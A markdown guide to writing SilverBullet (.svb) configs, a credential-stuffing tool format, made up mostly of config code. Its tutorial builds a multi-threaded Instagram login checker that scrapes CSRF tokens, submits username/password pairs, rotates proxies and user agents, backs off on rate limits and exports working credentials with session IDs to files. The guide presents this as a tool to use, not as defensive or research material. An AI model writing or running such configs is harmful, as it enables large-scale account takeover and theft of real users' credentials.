# SilverBullet (.svb) Configuration Guide

SilverBullet configurations offer a balance between simplicity and power, using a structured format that's easy to read and modify. They excel at handling complex workflows with multiple steps and conditions.

## Basic Structure

SilverBullet configs use a section-based format:

```
[CONFIG]
Name=Config Name
Author=Your Name
Version=1.0

[GLOBAL]
# Global settings and variables

[REQUEST]
# HTTP request definitions

[PARSE]
# Data extraction rules

[LOGIC]
# Conditional logic and flow control

[OUTPUT]
# Result formatting and export
```

## Configuration Sections

### CONFIG Section
```
[CONFIG]
Name=Advanced Login Checker
Author=Your Name
Version=2.0
Description=Multi-step authentication checker
Threads=75
Timeout=25
ProxyRotation=RoundRobin
UserAgentRotation=true
```

### GLOBAL Section
```
[GLOBAL]
BASE_URL=https://api.example.com
API_VERSION=v2
DEFAULT_HEADERS=Accept: application/json
RETRY_COUNT=3
DELAY_BETWEEN_REQUESTS=1000
```

### REQUEST Section
```
[REQUEST:initial]
URL={BASE_URL}/auth/init
METHOD=GET
HEADERS=
    User-Agent: {useragent}
    Accept: application/json
SAVE_RESPONSE=init_response

[REQUEST:login]
URL={BASE_URL}/auth/login
METHOD=POST
HEADERS=
    Content-Type: application/x-www-form-urlencoded
    User-Agent: {useragent}
    X-API-Key: {api_key}
BODY=username={username}&password={password}&init_token={init_token}
SAVE_RESPONSE=login_response
```

### PARSE Section
```
[PARSE:init_token]
SOURCE=init_response
PATTERN="token":"([^"]+)"
SAVE_AS=init_token

[PARSE:session_data]
SOURCE=login_response
PATTERN="session_id":"([^"]+)","user_id":(\d+)
SAVE_AS=session_id,user_id

[PARSE:error_message]
SOURCE=login_response
PATTERN="error":"([^"]+)"
SAVE_AS=error_msg
```

### LOGIC Section
```
[LOGIC:main_flow]
IF init_token EXISTS
    EXECUTE login
ELSE
    LOG "Failed to get initial token"
    SET_RESULT FAIL
END

IF login_response CONTAINS "success"
    SET_RESULT SUCCESS
    SAVE_DATA user_id,session_id
ELSE IF login_response CONTAINS "2fa_required"
    EXECUTE two_factor
ELSE
    SET_RESULT FAIL
    LOG "Login failed: {error_msg}"
END
```

## Tutorial: Building a Complete Config

### Step 1: Basic Setup
```
[CONFIG]
Name=Instagram Advanced Checker
Author=Your Name
Version=1.0
Threads=50

[GLOBAL]
BASE_URL=https://www.instagram.com
API_URL=https://www.instagram.com/api
```

### Step 2: Initial Request
```
[REQUEST:get_csrf]
URL={BASE_URL}/
METHOD=GET
HEADERS=
    User-Agent: {useragent}
SAVE_RESPONSE=csrf_page
```

### Step 3: Parse CSRF Token
```
[PARSE:csrf_token]
SOURCE=csrf_page
PATTERN=csrf_token["\s]*:[\s"]*([^"',\s}]+)
SAVE_AS=csrf_token
```

### Step 4: Login Request
```
[REQUEST:login_attempt]
URL={BASE_URL}/accounts/login/ajax/
METHOD=POST
HEADERS=
    Content-Type: application/x-www-form-urlencoded
    X-CSRFToken: {csrf_token}
    X-Instagram-AJAX: 1
    X-IG-App-ID: 936619743392459
    User-Agent: {useragent}
BODY=enc_password=#pwd={password}:{timestamp}&username={username}
SAVE_RESPONSE=login_response
```

### Step 5: Response Logic
```
[LOGIC:validate_login]
IF login_response CONTAINS "\"authenticated\":true"
    PARSE user_info FROM login_response
    SET_RESULT SUCCESS
    LOG "Login successful for {username}"
ELSE IF login_response CONTAINS "checkpoint_required"
    SET_RESULT CUSTOM checkpoint
    LOG "Checkpoint required"
ELSE IF login_response CONTAINS "rate_limit"
    SET_RESULT BAN
    LOG "Rate limited"
ELSE
    SET_RESULT FAIL
    LOG "Login failed"
END
```

## Advanced Features

### Custom Functions
```
[FUNCTION:generate_signature]
INPUT=data
CODE=
    import hashlib
    return hashlib.md5(data.encode()).hexdigest()
END

[FUNCTION:validate_email]
INPUT=email
CODE=
    import re
    return bool(re.match(r'^[^@]+@[^@]+\.[^@]+$', email))
END
```

### Loops and Iterations
```
[LOGIC:retry_loop]
SET retry_count = 0
WHILE retry_count < 3
    EXECUTE api_request
    IF api_request SUCCESS
        BREAK
    ELSE
        INCREMENT retry_count
        DELAY 2000
    END
END
```

### Data Export
```
[OUTPUT:success_results]
FORMAT=JSON
FIELDS=username,password,user_id,session_id
FILE=results/success_{timestamp}.json

[OUTPUT:failed_results]
FORMAT=CSV
FIELDS=username,password,error_msg
FILE=results/failed_{timestamp}.csv
```

## Variables and Data Types

- **String variables**: `username = "test"`
- **Numeric variables**: `retry_count = 3`
- **Boolean variables**: `is_success = true`
- **Array variables**: `user_ids = [1, 2, 3]`
- **Object variables**: `user_data = {"id": 123, "name": "test"}`

## Best Practices

1. **Use descriptive section names** for better organization
2. **Modularize complex logic** into separate functions
3. **Include comprehensive error handling** in LOGIC sections
4. **Use appropriate data types** for variables
5. **Test configurations incrementally** during development

## Common Patterns

### API Authentication Flow
```
[REQUEST:token_request]
URL=https://api.example.com/oauth/token
METHOD=POST
BODY=grant_type=password&username={username}&password={password}

[PARSE:access_token]
SOURCE=token_request
PATTERN="access_token":"([^"]+)"
SAVE_AS=access_token

[REQUEST:api_call]
URL=https://api.example.com/data
METHOD=GET
HEADERS=Authorization: Bearer {access_token}
```

### Multi-Step Form Submission
```
[LOGIC:form_flow]
EXECUTE get_form_page
PARSE form_fields FROM form_page
EXECUTE submit_form WITH form_fields
VALIDATE submission_result
END
```

### Rate Limit Handling
```
[LOGIC:rate_limit_handler]
IF response CONTAINS "rate_limit"
    DELAY RANDOM(5000, 15000)
    RETRY
ELSE IF response STATUS 429
    DELAY 60000
    RETRY
END
```

## Performance Considerations

- Use efficient parsing patterns
- Minimize unnecessary requests
- Implement proper caching when possible
- Monitor memory usage with large datasets
- Use appropriate thread counts

## Example Complete Config

See `examples/svb/advanced_checker.svb` for a complete working example.

## Related Resources

- [Directory Structure Guide](../structure.md)
- [OpenBullet (.opk) Guide](opk-guide.md) - For JSON-based configs
- [LoliScript (.loli) Guide](loli-guide.md) - For scripting
- [Anomaly (.anom) Guide](anom-guide.md) - For streamlined configs
- [Examples Directory](../../examples/svb/)